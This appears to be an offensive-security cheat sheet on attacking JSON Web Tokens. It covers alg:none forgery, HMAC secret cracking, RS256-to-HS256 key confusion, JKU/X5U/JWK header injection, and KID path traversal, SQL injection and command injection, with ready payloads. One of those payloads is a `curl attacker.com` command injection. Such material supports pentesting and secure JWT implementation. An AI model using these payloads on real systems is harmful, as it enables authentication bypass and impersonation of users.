# 🔐 JWT Attacks — JSON Web Token Exploitation Arsenal

JWT attack techniques from trivial (alg:none) to advanced (JKU injection, key confusion). JWTs are self-contained auth tokens — if you can forge them, you can impersonate any user. Every attack targets the signature verification step.

## Basic (Start Here)

1. **Algorithm: none** — Change the JWT header `"alg"` from `"HS256"` to `"none"`, remove the signature (everything after the second dot), keep the trailing dot. If the server doesn't enforce algorithm validation, the token is accepted without any signature. Variations: `"None"`, `"NONE"`, `"nOnE"` — case-sensitive checks may miss these.

2. **Missing signature validation** — Some implementations decode the JWT payload without ever checking the signature. Modify any claim (change `"sub":"user"` to `"sub":"admin"`) and send it unchanged. If it works, the server never validates signatures.

3. **Weak HMAC secret** — HS256/HS384/HS512 use a shared secret. If it's weak (`secret`, `password`, `changeme`, company name), crack it with hashcat: mode 16500 against a wordlist. Once cracked, forge any token signed with the known secret.

4. **Claim manipulation after cracking** — After obtaining the signing key, modify: `"role":"admin"`, `"is_admin":true`, `"sub":"victim_user_id"`, `"exp":9999999999` (far future expiry). Re-sign with the cracked key. Full identity impersonation.

5. **Expired token acceptance** — Send a token with `"exp"` in the past. If the server doesn't validate expiration, any previously captured JWT works forever. Also test: remove the `exp` claim entirely.

6. **Token not invalidated on password change/logout** — JWTs are stateless — the server may not track revocation. Change password → old JWT still works. Logout → old JWT still works. This is by design in many apps but creates ATO persistence.

## Key Confusion & Algorithm Attacks

1. **RS256 → HS256 key confusion** — Server expects RS256 (asymmetric). Change `"alg"` to `"HS256"`. Sign the token using the server's **public key** (which is often exposed at `/.well-known/jwks.json` or in the TLS certificate) as the HMAC secret. If the server uses the same key variable for both RSA verification and HMAC verification, it will verify the HMAC signature using the public key. (CVE-2016-10555 — Auth0, CVE-2016-5431 — multiple libraries)

2. **Algorithm substitution with ECDSA** — ES256 → HS256 confusion works the same way as RS256. Some libraries also accept ES256 signatures of all zeros (CVE-2022-21449 — Java `Psychic Signatures` bug). ECDSA with `r=0, s=0` was accepted as valid.

3. **JWE vs JWS confusion** — Application expects JWS (signed) but also accepts JWE (encrypted). Send a JWE token with `"alg":"dir"` (direct key agreement) and `"enc":"A128GCM"`. If the server decrypts instead of verifying signature, you can craft arbitrary claims.

## Header Injection Attacks

1. **JKU (JWK Set URL) injection** — Set `"jku":"https://attacker.com/.well-known/jwks.json"` in the JWT header. Host a JWK set at that URL containing your own key pair. Sign the token with your private key. If the server fetches the JKU URL without validating it's trusted, your signature verifies. Bypass: use `jku=https://trusted.com/.well-known/../../../@attacker.com/jwks.json` for URL parsing confusion.

2. **X5U (X.509 URL) injection** — Same concept as JKU but with X.509 certificate chain: `"x5u":"https://attacker.com/cert.pem"`. Server fetches your cert chain and uses it to verify the signature you created.

3. **X5C (X.509 Certificate Chain) header** — Embed your self-signed certificate directly in the JWT header as `"x5c":["BASE64_CERT"]`. If the server trusts the embedded certificate without validating against a CA or pinned certificate, your token is accepted.

4. **JWK (embedded key) injection** — Include `"jwk":{"kty":"RSA","n":"...","e":"..."}` in the JWT header with your own public key. Sign with your private key. Server extracts the embedded key and uses it to verify — circular trust. (CVE-2018-0114 — Cisco)

## KID (Key ID) Injection

1. **KID path traversal** — `"kid":"../../dev/null"` — If the server reads the signing key from a file based on `kid`, path traversal to `/dev/null` (empty file) means the key is empty string. Sign with empty secret: `HMACSHA256(header.payload, "")`.

2. **KID SQL injection** — `"kid":"' UNION SELECT 'attacker-controlled-secret' FROM dual--"` — If `kid` is used in a SQL query to fetch the key, inject SQL to return your own key value. Sign the token with that value.

3. **KID command injection** — `"kid":"|curl attacker.com/key"` — If `kid` is passed to a shell command (unlikely but found in CTFs and poorly coded implementations), inject commands.

4. **KID pointing to predictable file** — `"kid":"public.pem"` or `"kid":"key1"` — try common key filenames. If you can determine which file the server uses, and that file is publicly accessible (e.g., the public key), use RS256→HS256 confusion with that file's content.

## WAF Bypass

1. **JWT in different locations** — Token not just in `Authorization: Bearer`. Check: cookies (often `jwt=` or `token=`), query parameters (`?token=`), request body, custom headers (`X-Auth-Token`). WAFs may not inspect all locations.

2. **Whitespace and encoding in header** — Add whitespace in JSON header: `{ "alg" : "none" }` vs `{"alg":"none"}`. Some validators are strict about formatting while JWT libraries are lenient.

3. **Base64url padding variations** — JWT uses base64url without padding. Adding `=` padding or using standard base64 (with `+/` instead of `-_`) may confuse validation but be accepted by the decoder.

4. **Nested JWTs** — JWE wrapping JWS or vice versa. The outer token may be validated differently than the inner token. Send claims in the inner JWT while the outer passes superficial checks.


## Scenario-Based Attacks

### Scenario 1: alg:none Attack
```
Header: {"alg":"none","typ":"JWT"}
Token: base64(header).base64(payload).
Note: Signature is EMPTY after the last dot
# Python:
# import base64, json
# token = base64url(json.dumps({"alg":"none"})) + "." + base64url(json.dumps({"sub":"admin"})) + "."
```

### Scenario 2: RS256 to HS256 Key Confusion
```
# 1. Get public key from /.well-known/jwks.json or /jwks.json
# 2. Use the public key as HMAC secret with HS256 algo
# 3. Forge token: jwt.encode(payload, public_key, algorithm="HS256")
```

### Scenario 3: JKU Injection
```
Header: {"alg":"RS256","jku":"https://attacker.com/jwks.json","kid":"evil"}
Payload: {"sub":"admin","role":"admin"}
Sign with your private key, host JWKS at attacker.com/jwks.json
```

### Scenario 4: KID Path Traversal
```
Header: {"alg":"HS256","kid":"../../dev/null"}
Sign with empty string as HMAC secret
Also try: /proc/1/environ, C:\Windows\win.ini
```

### Scenario 5: KID SQL Injection
```
"kid": "' UNION SELECT 'my-custom-secret' --"
"kid": "' UNION SELECT 'my-custom-secret' #"
Then sign JWT with 'my-custom-secret' as HMAC secret
```

### Scenario 6: JWK Embedded Key Injection
```
Header: {"alg":"RS256","jwk":{"kty":"RSA","n":"YOUR_MOD","e":"AQAB"}}
Sign with your private key, embed public key in header
```

### Scenario 7: Weak Secret Cracking
```
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
# Common secrets: secret, password, changeme, 123456, jwt, token
```

### Scenario 8: Claim Manipulation
```
{"role":"admin","is_admin":true}
{"sub":"victim_id","email":"victim@target.com"}
{"sub":"admin","exp":9999999999}
{"email_verified":true}
{"scope":"read:admin write:admin"}
```

### Scenario 9: JWT in Cookie
```
Cookie: session=eyJhbGciOiJIUzI1NiJ9.payload.signature
Check: HttpOnly, Secure, SameSite flags
Check: Can JWT be set from subdomain?
```

### Scenario 10: JWT Leakage Vectors
```
URL params: ?token=JWT
URL fragments: #access_token=JWT
POST body: token=JWT
Custom header: X-Auth-Token: JWT
```

## Detection Signatures

- **JWT presence**: Look for three base64-segments separated by dots in cookies, headers, URL params. Decode header: starts with `{"alg":` or `{"typ":"JWT"`.
- **Key exposure**: Check `/.well-known/jwks.json`, `/.well-known/openid-configuration`, `/oauth/discovery/keys`, `/api/keys`. Public keys enable RS→HS confusion attacks.
- **Algorithm support**: Send tokens with different `alg` values and observe errors. "Algorithm not supported" means the server validates. No error or different behavior means it may accept any algorithm.
- **Expiration handling**: Send expired token. If accepted → broken exp validation. Send token without exp → test if claim is required.
- **Tools**: jwt.io (decode/inspect), jwt_tool (automated attack suite), hashcat mode 16500 (HS256 cracking), Burp JWT Editor extension.
